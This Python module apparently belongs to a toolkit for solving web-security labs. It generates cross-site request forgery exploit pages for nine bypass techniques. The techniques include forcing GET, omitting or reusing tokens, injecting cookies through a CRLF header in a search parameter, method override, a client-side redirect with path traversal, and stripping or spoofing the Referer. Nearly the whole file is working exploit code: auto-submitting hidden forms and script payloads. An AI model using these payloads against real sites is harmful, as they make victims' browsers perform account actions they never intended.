from __future__ import annotations

from dataclasses import dataclass
from typing import Callable
from urllib.parse import quote, urlencode

from ..client import host

_AUTO = "<script>document.forms[0].submit();</script>"
_IMG = '<img src="{src}" onerror="document.forms[0].submit();">'
_INJECT = "{lab}/?search=test%0d%0aSet-Cookie:%20{name}={value}%3b%20SameSite=None"
_NAV = '<script>document.location = "{url}"</script>'
_META = '<meta name="referrer" content="{policy}">'


@dataclass
class Env:
    lab: str
    action: str
    fields: dict[str, str]
    token_name: str = "csrf"
    token_value: str | None = None
    cookie_name: str = "csrfKey"
    cookie_value: str | None = None
    redirect: str = "/post/comment/confirmation"
    redirect_param: str = "postId"
    traversal: str = "1/../.."


@dataclass
class Form:
    lab: str
    action: str
    fields: dict[str, str]
    method: str = "POST"
    token_name: str = "csrf"
    token_value: str | None = None
    inject_name: str | None = None
    inject_value: str | None = None
    referrer: str | None = None
    prefix: str = ""

    def html(self) -> str:
        inputs = [f'<input type="hidden" name="{n}" value="{v}">' for n, v in self.fields.items()]
        if self.token_value is not None:
            inputs.append(f'<input type="hidden" name="{self.token_name}" value="{self.token_value}">')
        head = (_META.format(policy=self.referrer) if self.referrer is not None else "") + self.prefix
        form = f'<form method="{self.method}" action="{self.lab}{self.action}">' + "".join(inputs) + "</form>"
        if self.inject_name is not None:
            src = _INJECT.format(lab=self.lab, name=self.inject_name, value=self.inject_value)
            return head + form + _IMG.format(src=src)
        return head + form + _AUTO


@dataclass
class Nav:
    url: str

    def html(self) -> str:
        return _NAV.format(url=self.url)


@dataclass
class Bypass:
    name: str
    build: Callable[[Env], Form | Nav]
    needs_token: bool = False
    needs_cookie: bool = False


def _form(env: Env, **kw) -> Form:
    return Form(env.lab, env.action, env.fields, token_name=env.token_name, **kw)


def _method(env: Env) -> Form:
    return _form(env, method="GET")


def _missing(env: Env) -> Form:
    return _form(env)


def _reuse(env: Env) -> Form:
    return _form(env, token_value=env.token_value)


def _cookie_key(env: Env) -> Form:
    return _form(env, token_value=env.token_value, inject_name=env.cookie_name, inject_value=env.cookie_value)


def _cookie_dup(env: Env) -> Form:
    return _form(env, token_value="fake", inject_name=env.token_name, inject_value="fake")


def _method_override(env: Env) -> Nav:
    qs = urlencode({**env.fields, "_method": "POST"})
    return Nav(f"{env.lab}{env.action}?{qs}")


def _client_redirect(env: Env) -> Nav:
    query = "%26".join(f"{k}={quote(v)}" for k, v in env.fields.items())
    target = f"{env.traversal}{env.action}?{query}"
    return Nav(f"{env.lab}{env.redirect}?{env.redirect_param}={target}")


def _referer_absent(env: Env) -> Form:
    return _form(env, referrer="no-referrer")


def _referer_broken(env: Env) -> Form:
    push = f'<script>history.pushState("", "", "/?{host(env.lab)}")</script>'
    return _form(env, referrer="unsafe-url", prefix=push)


ALL = [
    Bypass("method", _method),
    Bypass("missing", _missing),
    Bypass("reuse", _reuse, needs_token=True),
    Bypass("cookie-key", _cookie_key, needs_token=True, needs_cookie=True),
    Bypass("cookie-dup", _cookie_dup),
    Bypass("method-override", _method_override),
    Bypass("client-redirect", _client_redirect),
    Bypass("referer-absent", _referer_absent),
    Bypass("referer-broken", _referer_broken),
]

BY_NAME = {b.name: b for b in ALL}
